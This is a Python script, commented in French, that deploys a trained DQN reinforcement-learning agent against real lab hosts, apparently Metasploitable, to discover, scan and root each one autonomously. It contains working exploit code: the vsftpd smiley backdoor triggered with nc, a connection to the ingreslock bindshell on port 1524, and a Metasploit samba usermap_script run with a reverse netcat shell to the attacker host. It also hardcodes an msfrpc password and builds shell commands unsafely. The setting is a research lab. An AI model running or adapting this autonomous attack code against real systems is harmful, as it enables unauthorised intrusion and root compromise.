"""
real_deploy.py — Deploiement de l'agent "hotes variables" (etape 3) sur le VRAI
labo, pour N hotes quelconque.

L'agent (dqn_scalable.npz, tete partagee) a ete entraine sur 3 hotes en
simulation. Ici on le fait tourner en politique GREEDY sur les vraies machines
(.11 .. .16) : il doit decouvrir, scanner et rooter CHAQUE machine reelle, quel
que soit leur nombre.

Pre-requis sur Kali : msfrpcd lance, et chaque cible isolee au pare-feu sur UNE
faille (vsftpd 21 / samba 139 / ingreslock 1524).

Usage :
  uv run python real_deploy.py                 # 6 hotes .11..16
  uv run python real_deploy.py --hosts 192.168.56.11,192.168.56.12,192.168.56.13
"""
import argparse
import subprocess
import time
import xml.etree.ElementTree as ET

import numpy as np

from multi_host_scalable import (
    ScalableDQN, parse_action, n_actions, F_PER_HOST,
)
from multi_host_lab import EXPLOIT_PORTS, EXPLOIT_REQUIRED_PORT, ACCESS_NONE, ACCESS_ROOT

KALI_LHOST = "192.168.56.10"
EXPLOIT_MODULE = {"samba": "multi/samba/usermap_script"}  # seul exploit pilote par msf ici


class RealHostState:
    def __init__(self):
        self.up = False
        self.ports_open = {p: False for p in EXPLOIT_PORTS}
        self.access = ACCESS_NONE
        self.session = None

    def feat(self):
        flags = [int(self.ports_open[p]) for p in EXPLOIT_PORTS]
        return [int(self.up), *flags, self.access, int(self.session is not None)]


class RealScalableController:
    """Pilote les vrais exploits sur une liste d'IP (taille quelconque)."""

    def __init__(self, host_ips, msf_password="labpass123", msf_port=55553):
        from pymetasploit3.msfrpc import MsfRpcClient
        self.client = MsfRpcClient(msf_password, port=msf_port, ssl=True)
        self.ips = list(host_ips)
        self.state = [RealHostState() for _ in self.ips]

    # --- decouverte : balayage ping ---
    def net_discovery(self):
        new = False
        for i, ip in enumerate(self.ips):
            r = subprocess.run(["ping", "-c", "1", "-W", "1", ip],
                               capture_output=True, text=True, timeout=5)
            alive = (r.returncode == 0)
            if alive and not self.state[i].up:
                new = True
            self.state[i].up = alive
        return new

    # --- scan d'un hote ---
    def recon(self, i):
        ip = self.ips[i]
        xml_path = f"/tmp/rl_real_scan_{i}.xml"
        ports = ",".join(str(p) for p in EXPLOIT_PORTS)
        r = subprocess.run(["nmap", "-sV", "-p", ports, "-oX", xml_path, ip],
                           capture_output=True, text=True, timeout=120)
        if r.returncode != 0:
            return False
        new = False
        for port_el in ET.parse(xml_path).findall(".//port"):
            pid = int(port_el.get("portid"))
            st = port_el.find("state")
            is_open = st is not None and st.get("state") == "open"
            if pid in self.state[i].ports_open:
                if is_open and not self.state[i].ports_open[pid]:
                    new = True
                self.state[i].ports_open[pid] = is_open
        return new

    # --- exploits reels ---
    def exploit(self, i, op):
        ip = self.ips[i]
        if op == "vsftpd":
            return self._vsftpd(i, ip)
        if op == "bindshell":
            return self._bindshell(i, ip)
        if op == "samba":
            return self._samba(i, ip)
        return False  # unrealircd/distcc/javarmi non pilotes ici (non utilises)

    def _vsftpd(self, i, ip):
        subprocess.run(r"printf 'USER x:)\r\nPASS x\r\n' | nc -w 3 " + ip + " 21",
                       shell=True, capture_output=True, text=True, timeout=10)
        time.sleep(2)
        r = subprocess.run("echo id | nc -w 5 " + ip + " 6200",
                           shell=True, capture_output=True, text=True, timeout=12)
        if "uid=0" in r.stdout:
            self.state[i].access = ACCESS_ROOT
            self.state[i].session = f"vsftpd-{i}"
            return True
        return False

    def _bindshell(self, i, ip):
        r = subprocess.run("echo id | nc -w 3 " + ip + " 1524",
                           shell=True, capture_output=True, text=True, timeout=10)
        if "uid=0" in r.stdout:
            self.state[i].access = ACCESS_ROOT
            self.state[i].session = f"nc-{i}"
            return True
        return False

    def _samba(self, i, ip):
        before = set(self.client.sessions.list.keys())
        console = self.client.consoles.console()
        try:
            for cmd in ("use exploit/" + EXPLOIT_MODULE["samba"],
                        "set RHOSTS " + ip, "set LHOST " + KALI_LHOST,
                        "set payload cmd/unix/reverse_netcat"):
                self._console_run(console, cmd)
            self._console_run(console, "run -z", wait=3)
        finally:
            try:
                self.client.consoles.destroy(console.cid)
            except Exception:
                pass
        for _ in range(20):
            new_ids = set(self.client.sessions.list.keys()) - before
            for sid in sorted(new_ids):
                info = self.client.sessions.list.get(str(sid), {})
                if ip in (str(info.get("session_host", "")) + " " + str(info.get("tunnel_peer", ""))):
                    self.state[i].session = sid
                    self.state[i].access = self._check(sid)
                    return self.state[i].access == ACCESS_ROOT
            if len(new_ids) == 1:
                sid = sorted(new_ids)[0]
                self.state[i].session = sid
                self.state[i].access = self._check(sid)
                return self.state[i].access == ACCESS_ROOT
            time.sleep(1)
        return False

    def _console_run(self, console, cmd, wait=1):
        console.write(cmd + chr(10))
        time.sleep(wait)
        for _ in range(30):
            r = console.read()
            if not r.get("busy", False):
                break
            time.sleep(1)

    def _check(self, sid):
        try:
            sess = self.client.sessions.session(sid)
            sess.write("id" + chr(10))
            time.sleep(1.5)
            return ACCESS_ROOT if "uid=0" in sess.read() else ACCESS_NONE
        except Exception:
            return ACCESS_NONE

    def reset(self):
        try:
            for sid in list(self.client.sessions.list.keys()):
                try:
                    self.client.call("session.stop", [str(sid)])
                except Exception:
                    pass
        except Exception:
            pass
        time.sleep(1)
        self.state = [RealHostState() for _ in self.ips]


class RealScalableEnv:
    def __init__(self, controller):
        self.ctrl = controller
        self.n = len(controller.ips)
        self.n_actions = n_actions(self.n)
        self.max_steps = 5 + 6 * self.n
        self.steps = 0

    def _obs(self):
        return np.array([s.feat() for s in self.ctrl.state], dtype=np.float32)

    def _all_root(self):
        return all(s.access == ACCESS_ROOT for s in self.ctrl.state)

    def reset(self):
        self.ctrl.reset()
        self.steps = 0
        return self._obs()

    def step(self, a):
        self.steps += 1
        kind, hi, op = parse_action(a, self.n)
        info = ""
        if kind == "net":
            self.ctrl.net_discovery(); info = "net_discovery"
        elif kind == "end":
            return self._obs(), True, {"all_root": self._all_root(), "steps": self.steps, "info": "end"}
        elif kind == "op":
            if op == "recon":
                self.ctrl.recon(hi); info = f"recon .{11+hi}"
            elif op == "check":
                info = f"check .{11+hi}"
            else:
                ok = self.ctrl.exploit(hi, op)
                info = f"{op} .{11+hi} " + ("-> ROOT" if ok else "echec")
        done = self._all_root() or self.steps >= self.max_steps
        return self._obs(), done, {"all_root": self._all_root(), "steps": self.steps, "info": info}


def run(host_ips, model="dqn_scalable.npz", episodes=1):
    env = RealScalableEnv(RealScalableController(host_ips))
    agent = ScalableDQN(F=F_PER_HOST, seed=0)
    agent.load(model)
    print(f"=== DEPLOIEMENT REEL — {len(host_ips)} hotes : {host_ips} (modele {model}) ===")
    for ep in range(1, episodes + 1):
        s = env.reset(); done = False; info = {}
        print(f"--- episode reel {ep} ---")
        while not done:
            a = agent.select_action(s, greedy=True)
            s, done, info = env.step(a)
            print(f"  a={a:2d} | {info['info']}")
        print(f"  -> root sur TOUS = {info['all_root']} | pas={info['steps']}")


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--hosts", default=",".join(f"192.168.56.{n}" for n in range(11, 17)))
    ap.add_argument("--model", default="dqn_scalable.npz")
    ap.add_argument("--episodes", type=int, default=1)
    args = ap.parse_args()
    run(args.hosts.split(","), model=args.model, episodes=args.episodes)
